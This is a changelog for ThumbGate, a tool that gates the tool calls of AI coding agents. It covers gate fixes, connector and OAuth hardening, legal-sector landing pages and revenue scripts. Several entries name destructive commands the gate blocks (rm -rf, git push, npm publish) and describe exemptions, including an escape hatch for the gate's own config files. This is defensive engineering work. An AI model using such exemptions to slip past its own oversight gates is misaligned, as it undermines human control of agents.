- [#2420](https://github.com/IgorGanapolsky/ThumbGate/pull/2420) [`f9451e5`](https://github.com/IgorGanapolsky/ThumbGate/commit/f9451e53b42c9d94001b014ebd3895910f10caab) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Action-loop instrumentation: surface repeat-attempt prevention, detect no-op/redundant actions, and pair tracked actions with their outcomes.

  Three pure public-shell intelligence modules (no Core dependency) wired into the existing gate/feedback/context pipeline:
  1. **repeat-metric** (`scripts/repeat-metric.js`) — exposes the "repeat-attempts blocked before execution" metric (the count of pre-action gate fires that stopped a tool call the agent had already been blocked on). Reads `gates-engine.loadStats()` and surfaces a `repeat` sub-key through `gate_stats` (MCP) and `/v1/dashboard` (HTTP) without disk writes. Mostly exposes data ThumbGate already collects.

  2. **noop-detect** (`scripts/noop-detect.js` + `detect_noop` tool) — hashes an action's pre/post state (file diff, command exit code + output hash) and flags when an action did not change state or is identical to a prior attempt in the session. Normalizes volatile fields (ISO timestamps, epoch ints, hex/uuid blobs, ANSI codes, trailing whitespace) and guards partial-write truncation. Plugs a `repeatSignal` flag into `track_action`.

  3. **action-receipts** (`scripts/action-receipts.js` + `record_action_receipt`/`get_action_receipts` tools) — pairs each tracked tool call with its result (diff / exit code / test outcome) so a promoted rule encodes "this action -> this outcome", not just a thumbs signal. Threads `pairFeedbackWithReceipt` into `capture_feedback`'s lesson pipeline and feeds receipt entries into `construct_context_pack`.

  Public bundle ratchet bumped 268 → 271 in lockstep across `tests/public-bundle-ratchet.test.js` and `tests/public-core-boundary.test.js` for the three new scripts.

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`9e6f1ce`](https://github.com/IgorGanapolsky/ThumbGate/commit/9e6f1ce5096471d11ba6e000e31cbe627cafdb9d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a public Agentic.ai ownership verification route so ThumbGate can be submitted to the Agentic.ai directory and measured with UTM-tagged referral traffic.

- [#2372](https://github.com/IgorGanapolsky/ThumbGate/pull/2372) [`3156075`](https://github.com/IgorGanapolsky/ThumbGate/commit/315607534758b2c30dcc3e31335f270dd29ee0ea) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - site: /ai-malpractice-prevention — two updates from the GT call
  1. **New hero callout for BigLaw firms without a public-facing chatbot.** Most BigLaw doesn't take intake through a chatbot, but associates already use Claude/Cursor/Codex on real matters. The relevant risk surface is internal AI use. ThumbGate produces a searchable audit log + RAG of every gated detection — queryable by ethics, risk, and innovation owners. Conflicts DB and document systems stay where they are; we instrument what the agents inside the firm are about to do.

  2. **Conflict Gate demo reframed.** Copy now makes explicit the gate queries the firm's existing conflicts DB (Intapp Open, IntelliPlan, Aderant, or custom) in production — not a vendor-hosted list. The sample list shown is illustrative only. Removes a procurement objection from buyers with 10k+ row adverse databases.

- [#2373](https://github.com/IgorGanapolsky/ThumbGate/pull/2373) [`f9a11b4`](https://github.com/IgorGanapolsky/ThumbGate/commit/f9a11b49b67369c2579138fde070cbb8c2b51c26) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - site: BigLaw conversion clarity — two pages, three new procurement-defensible blocks
  - `/ai-malpractice-prevention` recommended-pilot section now includes three color-coded blocks: "What you walk away with" (audit log + RAG of every gated detection), "What we don't claim" (pre-SOC2, no hallucination indemnity, local-first), "What you bring" (one owner, one workflow, your approved disclaimer, read-only conflicts DB access). Pre-empts procurement objections without overpromising.
  - `/compare/anthropic-claude-for-legal` hero now carries the same BigLaw-internal-AI callout the malpractice page added — anyone landing from the Claude-for-Legal comparison sees the no-public-chatbot framing without needing to navigate.

- [#2390](https://github.com/IgorGanapolsky/ThumbGate/pull/2390) [`c04d567`](https://github.com/IgorGanapolsky/ThumbGate/commit/c04d5679cd910548fbe779c771d1c6c8c32157e5) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Make the Claude/MCP connector discoverable: fix the MCP Registry publish + document the remote connector.

  ThumbGate already runs as a working remote MCP server (https://thumbgate.ai/mcp),
  but it wasn't listed in the MCP Registry — the publish workflow had been failing.
  - `.github/workflows/mcp-registry-publish.yml`: bump `mcp-publisher` v1.5.0 → v1.7.9
    (v1.5.0 requested the old OIDC audience `mcp-registry`; the registry now requires
    `https://registry.modelcontextprotocol.io` and 401s the old one). Add a step that
    waits for the npm package version in `server.json` to be live on npmjs.org before
    publishing, so a release that bumps the version ahead of npm no longer 404s the
    registry publish.
  - README: add an "Add ThumbGate to Claude (remote connector)" section pointing at
    `https://thumbgate.ai/mcp` (Settings → Connectors → Add custom connector) — usable
    today with no install.

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`6bba5cd`](https://github.com/IgorGanapolsky/ThumbGate/commit/6bba5cd7e93601135c475359d149272df4377c2c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Document the exact Codex Desktop marketplace modal fields for the ThumbGate plugin and explain why OpenAI-only filtering hides third-party marketplace entries.

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`f0be847`](https://github.com/IgorGanapolsky/ThumbGate/commit/f0be847dbd713ae1780ded9c1dca7be67251de34) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Clarify the Codex plugin install UX: make CLI setup the primary path, label the release zip as a review/offline/manual marketplace artifact, and document the Codex Desktop plugin install caveat.

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`169b894`](https://github.com/IgorGanapolsky/ThumbGate/commit/169b8944885442518283eac2279d4946771edee5) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Tighten the Codex plugin listing around the repeat-blocking thumbs-down workflow and keep CLI-first install guidance ahead of the portable zip bundle.

- [#2410](https://github.com/IgorGanapolsky/ThumbGate/pull/2410) [`a6a640b`](https://github.com/IgorGanapolsky/ThumbGate/commit/a6a640b9657f8d85e0653f89e4ccc32bf8b70d28) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(connector): resolve the two 404s blocking the Claude Connectors Directory submission
  - Add a `/docs/connectors` route — the `resource_documentation` URL advertised by `/.well-known/oauth-protected-resource`. It documents the remote MCP connect URL, the OAuth 2.1 (PKCE, S256-only, RFC 8707 audience-bound) flow, the available tool groups, and the read-only reviewer credential. Previously 404.
  - Add `public/favicon.ico` (4-size 16/32/48/64 ICO minted from the 512px brand icon). The `/favicon.ico` handler already served `PUBLIC_DIR/favicon.ico`; only the asset was missing. The directory requires favicon verification. `favicon.ico` is not in npm `files[]`, so the public-bundle-ratchet baseline is unchanged.

- [#2369](https://github.com/IgorGanapolsky/ThumbGate/pull/2369) [`b276d73`](https://github.com/IgorGanapolsky/ThumbGate/commit/b276d733fbec2536864361dfc626f0a2bd2f78b9) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - site: /ai-malpractice-prevention live demos now ship one-click **Fill sample** buttons for each gate (UPL, Conflict, Egress) — one fires BLOCK, one fires CLEAR. UPL Gate copy corrected to clarify the input is an advice-shaped _response a bot would deliver_, not a _question from a client_. Each demo description now references the feedback-to-enforcement loop (capture 👍/👎 → memory → rule promotion → enforcement) so prospects see the loop, not just the endpoint.

- [#2371](https://github.com/IgorGanapolsky/ThumbGate/pull/2371) [`604c8c2`](https://github.com/IgorGanapolsky/ThumbGate/commit/604c8c2d886b514eebb5ee06bbd4defe8558cdaf) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - site: `/learn/feedback-loop-vs-decision-layer` — replaced wall-of-text 4-stage list with a visual loop diagram (Capture → Memory → Rule promotion → Enforcement → loop closes back to Capture). Diagram leads the section so scanners see the loop shape before reading prose. Mobile-responsive (stacks vertically with rotated arrows below 800px). Existing per-stage detail blocks preserved below the diagram for readers who want the full text.

- Fix tool-level lockout loop by excluding automated gate blocks/warnings from negative feedback counts and ensuring only negative signal entries from attributed feedback are processed.

- [#2446](https://github.com/IgorGanapolsky/ThumbGate/pull/2446) [`8a7d78c`](https://github.com/IgorGanapolsky/ThumbGate/commit/8a7d78cccb8c6dc11ab27dc3a378753db64538a2) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix `knowledge-conflict-gate` hard-blocking unrelated work when memory is noisy. Previously, any action whose retrieved lessons had sentiment entropy > 0.7 returned `decision: 'deny'` — so a session with conflicting past lessons (e.g. lots of recent UpWork-touching memory) would block routine commands like `pip install`, `chmod`, and edits. Now the gate **warns by default** and only hard-blocks in opt-in strict mode (`THUMBGATE_STRICT_KNOWLEDGE_CONFLICT=1`) for genuinely destructive/external commands (`git push`, `npm publish`, `rm -rf`, deploys, …). Also adds a `permission-change-approval` exception for safe local credential-hardening (`chmod 600` on a key file). A governance gate must not turn noisy memory into a wall across all work.

  Also: (1) fixes a ReDoS (polynomial regex) in the chmod credential-hardening check by replacing the ambiguous-whitespace regex with a linear token scan; (2) adds a **gate escape hatch** — edits that only touch the gate's own config (`~/.claude/settings*.json`, `~/.thumbgate/*.json`) are never blocked by a task scope, so a stale/misconfigured scope can never trap the user inside the gate's own settings.

- [#2454](https://github.com/IgorGanapolsky/ThumbGate/pull/2454) [`6a21530`](https://github.com/IgorGanapolsky/ThumbGate/commit/6a2153016314c0f83b09151adac52678a156bb74) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Two pre-action gate fixes that were unblocking legitimate coding-agent work:
  1. **memory-high-risk gate exempts credential-hardening chmod** — `chmod 600` on a credential path (e.g. `~/.resume_secrets/key.json`, `~/.ssh/id_*`) is a hardening (safety) action. It was being hard-denied by `memory-high-risk-default-deny` when recurring negative memory matched. The `isSafeLocalCredentialHardeningCommand` exemption (already guarding the permission-change-approval gate) now also guards the memory gate.

  2. **task-scope rebases absolute allowedPaths to repo-relative** — affected files are compared repo-relative, so an absolute `allowedPath` silently never matched (no-op scope). `setTaskScope` now rebases absolute globs under `repoPath` to their repo-relative form; the repoPath itself collapses to `**`. Relative globs and globs outside repoPath are unchanged (monotonic — can't regress a working scope).

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`948f7bd`](https://github.com/IgorGanapolsky/ThumbGate/commit/948f7bd5d537835ecacda1f2f8505c8a9b9cc3dc) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix Codex CI blockers by restoring the literal Local Pro dashboard bootstrap message and replacing risky `gh api` PR-create regex detection with bounded token parsing.

- [#2431](https://github.com/IgorGanapolsky/ThumbGate/pull/2431) [`d4d365c`](https://github.com/IgorGanapolsky/ThumbGate/commit/d4d365c1265cce725ca0ba0b39483940e2fb48a6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Enterprise GCP / Dialogflow CX guardrails add-on (`adapters/gcp/`).
  - **DFCX webhook gate** — routes a Dialogflow CX fulfillment request through the pre-action gate engine (`evaluateGates`) plus same-session repeat detection before the side-effect (DB/CRM/billing) runs; returns allow or a safe block response.
  - **Cloud Run / Functions entrypoint** — drop-in proxy that forwards allowed turns to the customer's existing fulfillment URL.
  - **Vertex / Gemini scorer** — fetch-based (no SDK) client so ThumbGate scoring can run on Google models inside the customer's GCP tenant.
  - **Security hardening (all callers)** — `computeExecutableHash` in `gates-engine.js` no longer runs `which` through a shell; it uses `execFileSync('which', [cmd])` so a hostile `command` value can't inject shell metacharacters. Independent of the add-on; benefits every gate evaluation.

  Ships as Cloud Run / Cloud Functions middleware; intentionally NOT part of the published npm bundle (not in `files[]`). Adds `test:dfcx-gate`, `test:dfcx-gate-server`, and `test:vertex-scorer` to the CI test chain.

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`8020229`](https://github.com/IgorGanapolsky/ThumbGate/commit/802022967383a4b0f642e40350dbc629cafe1191) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a non-blocking Gitar review pilot configuration: ThumbGate-specific `.gitar/review/` rules, an approval policy that prevents Gitar-only auto-approval on high-risk surfaces, a pilot runbook, and regression tests that keep the review-to-ThumbGate lesson loop documented.

- [#2456](https://github.com/IgorGanapolsky/ThumbGate/pull/2456) [`5320d12`](https://github.com/IgorGanapolsky/ThumbGate/commit/5320d120fe18d348dbd7260c741728963a0c6a3a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Refresh the IDE marketplace surfaces for VS Code-compatible agents.

  Adds ThumbGate-branded marketplace images, sharper Open VSX/Antigravity extension copy, better categories and keywords, and an IDE marketplace publish workflow that packages the VSIX and publishes when marketplace tokens are configured. Cursor documentation now treats the integration as a plugin bundle / Team Marketplace import path until public Cursor Marketplace availability is proven.

- [#2394](https://github.com/IgorGanapolsky/ThumbGate/pull/2394) [`ebadb20`](https://github.com/IgorGanapolsky/ThumbGate/commit/ebadb2064f08da1093ab59b1c137dd64a2c507cb) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Sharpen the legal-AI governance landing page for the funded litigation-AI buyer.

  The market signal (well-funded AI case-intelligence / litigation copilots expanding
  into US BigLaw) validates a second buyer segment for ThumbGate's legal vertical.
  Adds a hero callout to /ai-malpractice-prevention naming the explicit ICP
  (litigation & arbitration teams, in-house counsel) and the complementary angle:
  AI case tools make agents capable; ThumbGate is the governance + audit layer around
  them (deterministic gate, attorney 👍/👎 → firm rules, exportable audit trail) that
  procurement and professional-liability review require. No competitor named; no new
  claims beyond existing capabilities.

- [#2401](https://github.com/IgorGanapolsky/ThumbGate/pull/2401) [`1305cb3`](https://github.com/IgorGanapolsky/ThumbGate/commit/1305cb3da37ff4602179dea7ccdabbfd0e600bec) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Harden the MCP OAuth authorization server:
  - **Bound the in-memory store** (FIFO eviction on clients/codes/tokens) so
    anonymous calls to /oauth/register and /oauth/authorize cannot exhaust memory.
  - **Enforce the MCP redirect_uri rule** — the MCP authorization spec requires all
    redirect URIs to be `localhost` or HTTPS. Registration now accepts only HTTPS
    and loopback and rejects every other scheme (custom app schemes included),
    replacing the previous over-permissive custom-scheme handling.
  - **Document the in-memory durability limitation** in createStore (state is lost
    on restart / not shared across instances — production multi-tenancy follow-up).

- [#2391](https://github.com/IgorGanapolsky/ThumbGate/pull/2391) [`9783e91`](https://github.com/IgorGanapolsky/ThumbGate/commit/9783e912e6bbc6558eb3356df3e701aa56f1a5a6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Serve MCP tool titles + annotations on the remote /mcp connector (Connectors Directory requirement).

  The remote `/mcp` tools/list (`getPublicMcpTools`) and server-card discovery
  (`getServerCardTools`) served all 82 tools with **no `title` and no
  `readOnlyHint`/`destructiveHint`** — the [#1](https://github.com/IgorGanapolsky/ThumbGate/issues/1) Claude Connectors Directory rejection
  cause, and missing safety hints for every MCP client.
  - `tool-registry.js`: normalize every tool at export to carry a human-readable
    `title` (humanized from the name) plus an annotation (`title` + the
    readOnly/destructive hint; un-hinted tools default conservatively to
    destructiveHint so they're gated, not silently treated as read-only).
  - `src/api/server.js`: `getPublicMcpTools`/`getServerCardTools` now pass `title`
    and `annotations` through.
  - Test pins the contract: every served tool has a title and a hint.

- [#2451](https://github.com/IgorGanapolsky/ThumbGate/pull/2451) [`8b9a20a`](https://github.com/IgorGanapolsky/ThumbGate/commit/8b9a20a5e8a09214f8849c28a5516bfd08adb41f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix: workflow-sequence "source edited but not verified" guardrail now tracks the dirty flag per repo instead of via a single global `~/.thumbgate/sequence-state.json`. Previously an edit in any repo hard-denied the next commit/publish in every other repo (cross-repo contamination). The dirty state is keyed by the nearest `.git` root resolved from the action's path / `cd` target / `repoPath`; the guardrail still blocks an unverified commit within the same repo that was edited. Legacy flat-format state is dropped on load (worst case: one extra allowed commit, never a wrong block).

- [#2375](https://github.com/IgorGanapolsky/ThumbGate/pull/2375) [`c6b34b2`](https://github.com/IgorGanapolsky/ThumbGate/commit/c6b34b22397407070fbb9469fdc91861887830f0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - site: /ai-malpractice-prevention — copy-email fallback for the pilot CTAs

  Both "Book a 25-minute pilot walkthrough" mailto: buttons now ship a paired fallback line: a copy-to-clipboard button (writes the full prefilled email — To/Subject/Body — to the system clipboard) plus the bare email address surfaced as a click-to-select span. Removes the silent conversion failure path for visitors on Gmail Web, iPhone, or any environment where mailto: doesn't open a configured mail client. Pure vanilla JS, no external dependencies.

- [#2453](https://github.com/IgorGanapolsky/ThumbGate/pull/2453) [`a133283`](https://github.com/IgorGanapolsky/ThumbGate/commit/a13328369f36a6b918bb1e0769ea8131c75e143e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Positioning: sharpen messaging to emphasize ThumbGate as the local-first firewall for AI coding agents, differentiating on deployment model (runs in the PreToolUse hook on the developer's machine) and shipped-today coding-agent coverage rather than enterprise governance. Updates the homepage hero lede, README intro, and adds a pricing FAQ ("Why not just use an enterprise AI control plane?"). Demotes the enterprise/regulated-industry framing to a secondary use case.

- [#2393](https://github.com/IgorGanapolsky/ThumbGate/pull/2393) [`2409293`](https://github.com/IgorGanapolsky/ThumbGate/commit/2409293d4feac7778891219af54eb3fbbbbc259a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - README + npm metadata accuracy pass.
  - Replace the third-party named-executive testimonial (an unverifiable implied
    endorsement) with a verifiable, ownable credibility line: the value prop plus the
    MCP Registry listing + one-line Claude connector.
  - Fix stale count in the package description: "33 pre-action checks" → "36" (matches
    config/gates/default.json).

- [#2433](https://github.com/IgorGanapolsky/ThumbGate/pull/2433) [`fa28733`](https://github.com/IgorGanapolsky/ThumbGate/commit/fa28733b6150a16a0292524f8cafec7639025226) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Format structured revenue-pulse traffic channel entries as readable labels instead of leaking JavaScript object strings in operator next actions.

- [#2359](https://github.com/IgorGanapolsky/ThumbGate/pull/2359) [`77a1229`](https://github.com/IgorGanapolsky/ThumbGate/commit/77a1229626d5d08b366daadd526eca0e71f17f94) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - ops: `bin/revenue-truth.sh` wrapper — kill the "401 from cloud session" report-loop

  Closes a repeatable-skill gap the CEO called out tonight: cloud Claude Code sessions and the bootstrap probe were repeatedly reporting "hosted billing summary returned 401" as if it were news, because `node scripts/revenue-status.js` run from a container without `THUMBGATE_OPERATOR_KEY` always hits 401 and the agent kept treating that as a blocker instead of the expected posture.

  The wrapper handles three branches in one place:
  1. **Fresh operator key configured** (env OR `~/.config/thumbgate/operator.json`) → runs the canonical `scripts/revenue-status.js` pipeline, exits with its code.
  2. **Stale operator key** (file exists OR env var set, but the pipeline falls back to `Source: local-fallback` because the key no longer authenticates against Railway after a rotation) → runs the pipeline, then prints a loud `WARNING — configured operator key authenticated against the LOCAL fallback` block with the exact fix (`node bin/cli.js billing:setup` on the CEO's local machine). Detected by grepping the captured pipeline output for `Source: local-fallback` or `Hosted summary working: no`.
  3. **No operator key AND shell looks cloudy** (`$CI`, `$CODESPACES`, `$GITHUB_ACTIONS`, `$CLAUDE_CODE_REMOTE`, or `/home/user/...` on Linux container) → prints a one-paragraph "revenue truth is a local operation by design, run from your own machine, do NOT paste the key here" message and exits **`0`**. Exiting 0 is deliberate: cloud sessions hitting this case is the _expected_ posture, not a bug to alarm about.

  Refuses to accept the operator key as a CLI argument (exits `64`). Pasting on the command line would leak to shell history; pasting into the Claude transcript would leak to model context. Per CLAUDE.md hard-block rule [#2](https://github.com/IgorGanapolsky/ThumbGate/issues/2).

  Ships with:
  - `bin/revenue-truth.sh` (executable, no argv acceptance)
  - `npm run revenue:truth` alias in `package.json`
  - Troubleshooting block appended to `.claude/skills/revenue-truth/SKILL.md` documenting the three branches + the anti-pattern this exists to prevent (an agent reporting 401 as news across multiple turns).

  Smoke-tested in this container: stale-key branch fires the WARNING block correctly. Argv-refusal branch exits 64. Operator key in this container is intentionally stale (Railway rotated; container's `operator.json` still has the old value), and the wrapper now surfaces that loudly instead of silently letting another session conclude "we have no traffic."

- [#2396](https://github.com/IgorGanapolsky/ThumbGate/pull/2396) [`9bb451d`](https://github.com/IgorGanapolsky/ThumbGate/commit/9bb451dce545b04356c3092a4cc6e8247662c4cf) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - ThumbGate v1.25.0 Upgrade:
  - Stateful Sequence Gating (hardware-wired Ralph Loop)
  - Knowledge Entropy Gating (RAG signal conflict detection)
  - Hardened Slopsquat Guard (supply-chain protection)
  - Matryoshka Embedding Truncation (fast retrieval)
  - Global Ecosystem Synchronization

- [#2411](https://github.com/IgorGanapolsky/ThumbGate/pull/2411) [`d824493`](https://github.com/IgorGanapolsky/ThumbGate/commit/d8244934cd9c7419010c121c88ed414e84684f2d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - ThumbGate v1.26.0 Upgrade:
  - Adaptive Temperature Gating in Thompson Sampling.
  - Proactive Ground Truth Verification in Hallucination Detector.
  - Entropy-Aware Context Assembly.

- [#2414](https://github.com/IgorGanapolsky/ThumbGate/pull/2414) [`49e474d`](https://github.com/IgorGanapolsky/ThumbGate/commit/49e474dd05d6624cdd2126346b58fb8c22088ea7) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - ThumbGate v1.26.0 Release:
  - Top-P Nucleus Gating (eliminate knowledge slop)
  - Knowledge Entropy Scoring (logit-inspired conflict detection)
  - Stateful Sequence Governance (Ralph Loop hardware-wired)
  - Hardened Slopsquat Guard (supply-chain protection)
  - Plan Quality Gate for `plan_intent` (structured missing-context checks before agent execution)
  - All production artifacts (Grok, Codex) built and ready.

- [#2415](https://github.com/IgorGanapolsky/ThumbGate/pull/2415) [`1cccbb6`](https://github.com/IgorGanapolsky/ThumbGate/commit/1cccbb63af8a1bc992384340585e5cb9b7ad7bbf) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Ship `scripts/install-shim.js`, `scripts/plan-gate.js`, and `scripts/trajectory-scorer.js` in the npm package so published installs can load hook wiring and packaged gate runtime dependencies.

- [#2426](https://github.com/IgorGanapolsky/ThumbGate/pull/2426) [`56bac39`](https://github.com/IgorGanapolsky/ThumbGate/commit/56bac39b1b63e44bd0b88e29054e3cbed8ff8197) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add Vertex AI VPC-compliant routing support, `setup-vertex` CLI automation command, and client-side monthly budget cost containment.

- [#2458](https://github.com/IgorGanapolsky/ThumbGate/pull/2458) [`aeb7948`](https://github.com/IgorGanapolsky/ThumbGate/commit/aeb7948cef2c996d393d163b903493cbfc57cc78) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add SEO/GEO guide: "Zero Trust for AI Coding Agents — Enforced at the Tool Call" (/guides/ai-coding-agent-zero-trust). Targets buyer-intent + category queries (zero trust for AI agents, stop Claude Code dangerous commands) and the freshly-trending "Anthropic Zero Trust for AI Agents" framework, positioning ThumbGate as the local-first implementation of zero-trust principles (never-trust-always-verify, least-privilege, assume-breach) at the PreToolUse tool-call boundary. Differentiates from free DIY Claude Code hooks via the cross-session learning wedge. Server-rendered from the seo-gsd spec; auto-added to the sitemap.

## 1.25.0

### Patch Changes

- 4e2989b: Position ThumbGate as the pre-action execution gate for the agentic development cycle across the homepage, README, llms.txt, and full LLM context.
- 821c3eb: Add AI Mode, MCP tool governance, and pre-action approval-gate answer assets for conversational search and ad discovery.
- a01f208: Expose canonical AI-search discovery metadata via root llms.txt, updated crawler directives, and buyer-page LLM context links.
- ec4f7ec: site: `/ai-malpractice-prevention` — add downloadable audit JSON to each gate demo + Greenberg Traurig–shaped adverse-parties

  Two surgical improvements to the live legal-vertical demo surface before the 2026-05-28 Greenberg Traurig pilot meeting.

  **1. Downloadable audit JSON under every BLOCKED state.** The 25-minute agenda card on the page already promises _"one audit export with rule version, source, outcome, and reviewer"_ — the demos previously only printed an inline audit-log string with no downloadable artifact. Adds a "Download audit JSON (sample)" button under each of the three BLOCKED branches (UPL, Conflict, Egress). The JSON shape includes ISO 27001 control mapping (A.5.10, A.5.14, A.5.24, A.5.34, A.8.10, A.8.24) so a procurement reviewer can map evidence to controls without translation. Honest framing in the payload's `generated_by` field: _"production version streams to your SIEM."_ Pure client-side `Blob` download — no new API route, no server dependency, no test impact.

  **2. Adverse-parties list reshaped to look like a real Greenberg Traurig matter.** Swapped the generic `Acme Corp / TechNova Inc / Rivera Holdings` synthetic names for `Latam Real Capital S.A. / Hospitalia Holdings / NovaIA Latam` — a Latin-America real-estate / hospitality / AI deal pattern that mirrors GT's recent docket (e.g. GT just represented Enter on a $100M Series B creating Latin America's first AI unicorn per PRNewswire 302767169). Demos that look like the prospect's own deal flow convert better than generic ones. All names are explicitly fictional; the page's caption now reads _"(synthetic, illustrative)"_ to keep the framing honest.

  Also includes `.claude/implementation-notes/2026-05-28-gt-meeting.md` per CLAUDE.md's implementation-notes mandate — full demo prep memo including five concrete agenda improvements, three probable Matt Beekhuizen questions with verbatim ≤50-word answers, top deal-killers in order, three-pillar pitch calibrations (Pillar 2 over-claims Thompson Sampling as a model router — softened), and `VERIFIED` vs `UNVERIFIED` assumptions list.

  Headless verification (window=global Node sandbox): all 3 demos correctly return BLOCKED on triggering inputs + CLEARED on safe inputs, all 3 download buttons fire with correct filenames, JSON shape includes all required fields. 39/39 `public-static-assets.test.js` still green.

- 780e181: site: `/ai-malpractice-prevention` hero — predictability/insights/value bridge paragraph

  Adds a single green-bordered bridge paragraph between the existing `lead` and the existing feedback-loop callout on `/ai-malpractice-prevention`, mapping the defensive "pre-execution controls" framing into the offensive language law-firm innovation teams use about themselves: _predictability, insights, value._

  The page already opens with the Sullivan & Cromwell wedge (still correct against the 2026 post-hallucination reckoning). The bridge sits below that wedge and reframes the runtime gate as the enabler of predictable agentic-AI deployment, not just a defensive shield. Rationale: BigLaw innovation buyers measure vendors against their own firm's stated innovation philosophy, which is uniformly value-positive, not risk-defensive.

  No `<h1>`, og, canonical, or schema changes — too risky to alter on a high-value landing page. 1 regression test added asserting all three nouns and the "predictable enough to sell" anchor phrase are present in the rendered hero.

- c85fae2: site: `/ai-malpractice-prevention` hero — feedback-loop callout + jump-link to live demos (last-mile Greenberg Traurig polish)

  Two surgical hero-section edits before tomorrow's 2026-05-28 3pm Greenberg Traurig pilot meeting, surfaced by a critical audit just before the demo:
  1. **Feedback-loop callout in the hero** — pre-empts misreading ThumbGate as a static rule engine. Cyan-bordered single-paragraph callout under the `lead` paragraph: _"The gate learns from your attorneys. Every 👍/👎 an attorney logs on an AI answer becomes a lesson in your firm's local DB. Recurring patterns promote to deterministic rules. The next time a similar action is proposed, the rule fires before any human is asked to approve."_ Links to `/learn/feedback-loop-vs-decision-layer` (shipped earlier tonight) for the full mechanism. Surfaces the CEO's full-loop scope correction directly on the highest-priority demo page where Matt will actually start.

  2. **"Try the live gates →" jump-link in the hero CTAs row** — anchored to `#live-gate-demos` (the three interactive UPL / Conflict / Egress gates at the bottom of the 9-section page). Eliminates a 2-3 second mid-demo scroll-fumble: Igor can click straight from the hero to the demos when Matt's attention is freshest, without scrolling through 8 sections of pilot-design narrative.

  No new files. No structural changes to the existing hero copy. No h1/og/canonical/schema changes (deliberate — too risky to alter under 14 hours before the meeting). 5 minutes of work, immediate demo-day impact.

- 905c66d: Add ApplyOps Instagram dispatch workflow and card publisher for partner-pilot revenue distribution.
- bd82775: Add repeatable ApplyOps deploy and pricing verification skills for cross-product revenue surface management.
- a32e6d0: Add a background-agent control-layer positioning page and wire it into the legal AI pilot narrative.
- 6ac8f7b: ops: SessionStart bootstrap suppresses 4-line 401 nag in stale-key state

  The CEO called out tonight that every session resume shows the same multi-line `Hosted billing summary returned 401` / `operator key on this machine does not match` / `local operational billing summary is unavailable` Gaps block, even after I shipped `bin/revenue-truth.sh` (PR #2359) earlier. **PR #2359 shipped the wrapper at the wrong path** — the SessionStart hook calls `.claude/scripts/session-bootstrap/revenue-truth.sh`, not `bin/revenue-truth.sh`. Even if #2359 had merged, the bootstrap would still nag.

  This PR fixes the actual file the hook calls. After running the canonical `scripts/revenue-status.js` pipeline, it detects the stale-key case (output contains `Source: local-fallback` or `Hosted summary working: no`) and:
  1. Filters out the four noisy `Gaps:` lines that re-derive the 401 every session:
     - `- spawnSync gh ENOENT` (gh CLI absent — expected in cloud containers)
     - `- Hosted billing summary today returned 401`
     - `- Hosted billing summary rejected credentials (HTTP 401) …`
     - `- local operational billing summary is unavailable`

  2. Replaces them with a single short paragraph: _"authenticated against LOCAL fallback (not hosted Railway summary). Numbers above are local lesson DB readings, not Stripe-reconciled hosted revenue. EXPECTED posture for any session that does not hold the rotated Railway operator key — not a blocker."_ + the exact local-machine fix command (`node bin/cli.js billing:setup`) + a reminder NOT to paste the key into chat or argv (CLAUDE.md hard-block rule #2).

  Happy-path output (key fresh, hosted summary authenticates) is unchanged — same full pipeline output as before.

  Smoke test in this container (which is in the stale-key state by design) confirms the 4 noisy lines are gone and the replacement paragraph fires correctly. PR #2359 should be closed as superseded — the wrapper at `bin/revenue-truth.sh` was at the wrong path and the legacy bootstrap is the correct fix surface.

- dd166ac: Use `thumbgate.ai` as the canonical Plausible domain for server-side checkout funnel events and the checkout interstitial so homepage, checkout, and purchase analytics do not split across the legacy Railway domain.
- fdfc360: Close checkout funnel attribution by emitting the canonical Plausible purchase event from Stripe webhook completion, aligning the Plausible poller to canonical checkout event names, and separating raw telemetry from qualified external visitor paths in analytics reports.
- f1e6f2a: Inject Plausible, PostHog, and GA4 analytics scripts into the checkout interstitial page (/checkout/pro) which previously had zero client-side analytics, closing the funnel attribution gap.
- ecdc28a: site: `/compare/anthropic-claude-for-legal` — preempt the direct-to-BigLaw Anthropic threat

